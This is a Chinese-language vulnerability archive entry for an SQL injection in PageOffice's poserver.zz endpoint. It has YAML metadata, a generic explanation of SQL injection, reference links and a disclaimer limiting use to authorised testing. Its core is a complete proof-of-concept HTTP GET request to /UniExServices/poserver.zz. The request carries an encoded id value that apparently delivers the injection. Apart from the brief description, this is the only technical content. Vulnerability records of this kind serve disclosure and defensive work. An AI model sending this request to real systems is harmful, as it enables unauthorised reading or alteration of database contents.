---
title: PageOffice poserver.zz SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: PageOffice
published: '2025-03-10'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/97b2140a-6059-42e7-8410-6eafc2801616
biupoc_url: https://poc.biu.life/ti/iwjHOlKvvd2AaiCjm_OB9WNyA6AEG0t4KAUdsLmuEcpgf95jFHTlmwg7TBpIdN0ZG3p76A7AuUaKlpWaEBnN
references:
- https://www.secevery.com/toBugInfo?id=1899002383482798082
---

# PageOffice poserver.zz SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iwjHOlKvvd2AaiCjm_OB9WNyA6AEG0t4KAUdsLmuEcpgf95jFHTlmwg7TBpIdN0ZG3p76A7AuUaKlpWaEBnN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：PageOffice
- **收录日期**：2025-03-10
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /UniExServices/poserver.zz?pgop=opendiskdoc&id=KmcgY3MtK3IpLSRfOXE9YmpkL2orbBdrKztnJCltInIrbDhyP24rOzhjPHI= HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip
Cache-Control: max-age=0
Connection: keep-alive
Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2025/2025_pageoffice-poserver-zz-sql注入漏洞.http`](../../pocs/2025/2025_pageoffice-poserver-zz-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/97b2140a-6059-42e7-8410-6eafc2801616
- https://www.secevery.com/toBugInfo?id=1899002383482798082
